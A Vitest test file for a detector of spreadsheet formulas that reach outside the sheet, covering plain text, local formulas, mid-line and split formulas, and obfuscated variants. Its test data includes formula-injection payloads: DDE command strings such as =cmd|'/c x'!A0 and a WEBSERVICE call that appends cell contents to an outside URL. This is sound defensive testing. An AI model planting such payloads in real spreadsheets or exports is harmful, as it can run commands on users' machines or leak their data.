import { describe, expect, it } from 'vitest'
import { mayReachOutside } from './formulas'

function asks(text: string, existing: string | null = '', replace = true): boolean {
  return mayReachOutside(text, existing, replace)
}

describe('mayReachOutside', () => {
  it('lets formulas through that only work with this sheet', () => {
    for (const text of ['=SUM(A1:A9)', '=A1*1.06+B2', '=IF(A1>0,"有货","缺货")', '=ROUND(SUM($B$2:$B$40)/12,2)', '=VLOOKUP(A2,D:F,3,FALSE)', '＝SUM（A1：A9）', '=(A1+B1)*50%', '+A1-B1', '=TODAY()']) {
      expect(asks(text), text).toBe(false)
    }
  })

  it('lets ordinary text, numbers and lists through', () => {
    for (const text of ['青瓷茶杯', '-12.50', '+86 138-0000-0000', '- 第一条\n- 第二条', '@张三 请看一下', '------', '=====', '2026-12-27', '单价 = 数量 x 12', '']) expect(asks(text), text).toBe(false)
  })

  it('asks about every function it does not know, not only the dangerous ones it does', () => {
    for (const text of [
      '=INDIRECT("a1")', '=OFFSET(A1,1,1)', '=LET(x,A1,x)', '=LAMBDA(x,x)(1)', '=NEWFUNCTION(1)', '=WEBSERVICE("https://example.com/?"&A1)', '=HYPERLINK("https://example.com")', '=_xlfn.IMAGE("x")',
      '+SUM(WEBSERVICE(A1))', '@SUM(HYPERLINK("a"))', '-IMPORTDATA("a")', '=S\u200bUM(A1)+R\u200bTD("a")', '＝ＷＥＢＳＥＲＶＩＣＥ（"a"）',
    ]) expect(asks(text), text).toBe(true)
  })

  it('asks about other files, other sheets, other programs and names', () => {
    for (const text of ["=cmd|'/c x'!A0", "+cmd|'/c x'!A0", "-2+3+cmd|'/c x'!A0", "@x|'y'!z", '=[book.xlsx]Sheet1!A1', "='D:\\x\\[a.xls]s'!A1", '=Sheet2!A1', '=myname', '=库存表']) expect(asks(text), text).toBe(true)
  })

  it('is as strict about a plus, a minus or an at sign in front as about an equals sign', () => {
    const reaching: ReadonlyArray<[string, string]> = [
      ['a quote', "+'sheet two'"], ['another sheet', '-sheet2!a1'], ['another file', '+c:\\books\\a.xls'], ['a shared folder', '@\\\\server\\share'], ['an address', '@https://example.com/a'],
      ['an address without its beginning', '-www.example.com'], ['another program', '+cmd|x'], ['a function', '-rtd("a")'],
    ]
    for (const [what, line] of reaching) {
      expect(asks(line), what).toBe(true)
      expect(asks(`茶杯,12,${line}`), `${what}, in the middle of a line`).toBe(true)
      expect(asks(`茶杯;${line};12`), `${what}, between semicolons`).toBe(true)
      expect(asks(`备注\n${line}`), `${what}, on the second line`).toBe(true)
    }
    for (const text of ['- 第一条', '@张三', '@张三 下午三点前发货', '- 甲,- 乙', '茶杯,-,12', '茶杯,12,-', "it's 12", '小心！易碎', 'https://example.com/a']) expect(asks(text), text).toBe(false)
  })

  it('asks about a formula that is not finished, the rest could follow', () => {
    for (const text of ['=', '=SUM(', '=A1&', '="abc', '=1)', '+', '@']) expect(asks(text), text).toBe(true)
  })

  it('looks at every line and not only the first', () => {
    expect(asks('备注\n=WEBSERVICE("https://example.com")')).toBe(true)
    expect(asks('备注\n合计\n=cmd|\'/c x\'!A0')).toBe(true)
    expect(asks('备注\n=SUM(A1:A2)')).toBe(false)
  })

  it('finds a formula in the middle of a line that a sheet would split into cells', () => {
    for (const text of ['茶杯,12,=NEWFUNCTION(1)', '茶杯;12;@cmd(1)', "茶杯,=cmd|'/c x'!A0", '"a","=NEWFUNCTION(1)"']) expect(asks(text), text).toBe(true)
    for (const text of ['茶杯,12,-5', '甲|乙|丙', '- 甲|乙', '注意，数量 = 12']) expect(asks(text), text).toBe(text.startsWith('-'))
  })

  it('does not let a formula be put together from harmless pieces', () => {
    // Adding to a box that already holds, or may hold, a formula.
    expect(asks('+B2', '=A1', false)).toBe(true)
    expect(asks('1', '=SUM(', false)).toBe(true)
    // Putting the equals sign in front of text that is already there.
    expect(asks('=1', '&A1', false)).toBe(true)
    expect(asks('=SUM(A1)', null, false)).toBe(true)
    expect(asks('&WEBSERVICE("a")', '', false)).toBe(true)
    // The last cell of the line was left open for it.
    expect(asks('sheet2!a1', '茶杯,=', false)).toBe(true)
    expect(asks('5', '茶杯,-', false)).toBe(false)
    // An empty box, or plain text after plain text, is fine.
    expect(asks('=SUM(A1)', '', false)).toBe(false)
    expect(asks('下午发货', '今天', false)).toBe(false)
    expect(asks('下午发货', null, false)).toBe(false)
  })
})
